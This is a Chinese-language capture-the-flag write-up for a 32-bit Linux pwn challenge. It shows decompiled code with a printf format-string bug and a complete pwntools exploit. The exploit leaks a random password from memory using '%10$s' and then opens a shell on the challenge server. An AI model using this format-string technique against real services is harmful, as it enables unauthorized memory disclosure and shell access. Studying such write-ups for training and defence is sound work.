
- [[#前置搜索|前置搜索]]
- [[#题目源码|题目源码]]
- [[#源码分析|源码分析]]
- [[#漏洞利用可行性分析|漏洞利用可行性分析]]
- [[#确认思路|确认思路]]
- [[#exp：|exp：]]
- [[#里程碑：第一道自己做出来的决赛题（踩了很多坑）|里程碑：第一道自己做出来的决赛题（踩了很多坑）]]


# 前置搜索

- 保护机制：Partial RELRO、Canary
- 平台：i386、little
- 文件类型：ELF（Linux）

# 题目源码
```c
int __cdecl main(int a1)
{
  unsigned int v1; // eax
  int result; // eax
  int fd; // [esp+0h] [ebp-84h]
  char nptr[16]; // [esp+4h] [ebp-80h] BYREF
  char buf[100]; // [esp+14h] [ebp-70h] BYREF
  unsigned int v6; // [esp+78h] [ebp-Ch]
  int *v7; // [esp+7Ch] [ebp-8h]

  v7 = &a1;
  v6 = __readgsdword(0x14u);
  setvbuf(stdout, 0, 2, 0);
  v1 = time(0);
  srand(v1);
  fd = open("/dev/urandom", 0);
  read(fd, &dword_804C044, 4u);
  printf("your name:");
  read(0, buf, 0x63u);
  printf("Hello,");
  printf(buf);
  printf("your passwd:");
  read(0, nptr, 0xFu);
  if ( atoi(nptr) == dword_804C044 )
  {
    puts("ok!!");
    system("/bin/sh");
  }
  else
  {
    puts("fail");
  }
  result = 0;
  if ( __readgsdword(0x14u) != v6 )
    sub_80493D0();
  return result;
}
```


# 源码分析

- fmt漏洞：printf(buf)
- 无栈溢出漏洞
- 存在直接获取shell的代码
- 达成条件：atoi后与0x804C044存储的值相等
- 值来源：linux系统自带伪随机数

# 漏洞利用可行性分析

- gdb调试，打两个断点
- 先获取随机数值，再输入密码，接着断点停留观察情况
- 能通过条件检查
- 漏洞可利用

# 确认思路

- 通过fmt泄露0x804C044的值即可


# exp：

```python
from pwn import *
import struct
import re

context(arch='i386', os='linux')
context.log_level = 'debug'

# p = process('./pwn')
p = remote('node5.buuoj.cn', 29405)

p.recvuntil(b'your name:')
p.send(p32(0x804C044) + b'%10$s' + b'AAAA')

p.recvuntil(b'Hello,')

content = p.recvuntil(b'your passwd:', drop=True)
print(content)

num = re.search(rb'D\xc0\x04\x08(.{4})AAAA', content)
print(u32(num.group(1)))

p.send(str(u32(num.group(1))).encode())

p.recvuntil(b'ok')

p.interactive()

```


注意，这里使用了正则表达式和AAAA分割垃圾数据

%s 可用于获取地址所存储的数据

偏移量通过 AAAA + %p. * 10 计算得出

# 里程碑：第一道自己做出来的决赛题（踩了很多坑）